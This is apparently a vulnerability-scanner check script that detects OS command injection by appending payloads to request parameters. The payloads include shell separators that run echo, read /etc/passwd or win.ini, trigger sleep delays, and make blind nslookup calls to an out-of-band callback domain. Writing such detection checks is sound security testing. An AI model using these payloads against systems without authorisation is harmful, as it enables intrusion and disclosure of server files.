// OS command injection (CWE-78): command output in the response, shell delays, plus
// {{oast:cmdi-oob}} lookups for blind cases (the out-of-band hit is filed when it arrives).

fn remediation() {
    "Do not pass user input to a shell; call programs with an argument vector and validate values against an allow-list."
}

fn check(ex) {
    let found = [];
    let base = scan.probe(ex.id);
    let file_re = "root:[^:\\n]*:0:0:|\\[fonts\\]";
    let base_file = regex_is_match(file_re, base.body);
    for p in kg_points(ex, 20) {
        let t = kg_token();
        let n = "" + kg_rand(1000, 9999);
        let echo = t + "_" + n;
        let hit = false;
        for q in kg_take([";echo " + echo, "|echo " + echo, "$(echo " + echo + ")", "`echo " + echo + "`", "&&echo " + echo,
                ";cat /etc/passwd", "&type %SYSTEMROOT%\\win.ini", "|type %SYSTEMROOT%\\win.ini"]) {
            let r = scan.probe(ex.id, p.id, p.value + q);
            let m = "";
            if r.body.contains(echo) {
                m = echo;
            } else if !base_file {
                let f = regex_find(file_re, r.body);
                if f != () { m = f; }
            }
            if m != "" {
                found.push(kg_issue("cmdi-output", "OS command injection", "critical", "firm", p, r,
                    "payload " + q + " → " + kg_around(r.body, m),
                    "A shell command in the value ran on the server and its output came back in the response.",
                    "78", remediation()));
                hit = true;
                break;
            }
        }
        if hit { continue; }
        let late = kg_delay_confirm(ex, p, [";sleep {s};", "|sleep {s}", "$(sleep {s})", "`sleep {s}`", "&& sleep {s} &&", "& ping -n {n} 127.0.0.1 &"], base);
        if late != () {
            found.push(kg_issue("cmdi-time", "OS command injection", "critical", "firm", p, late.r, late.evidence,
                "A shell command in the value ran on the server: the response waited as long as the command asked for.",
                "78", remediation()));
            continue;
        }
        // Blind: a DNS lookup of a fresh OAST domain.
        kg_blind(ex.id, p.id, p.value + ";nslookup {{oast:cmdi-oob}};", #{});
        kg_blind(ex.id, p.id, p.value + "$(nslookup {{oast:cmdi-oob}})", #{});
    }
    found
}
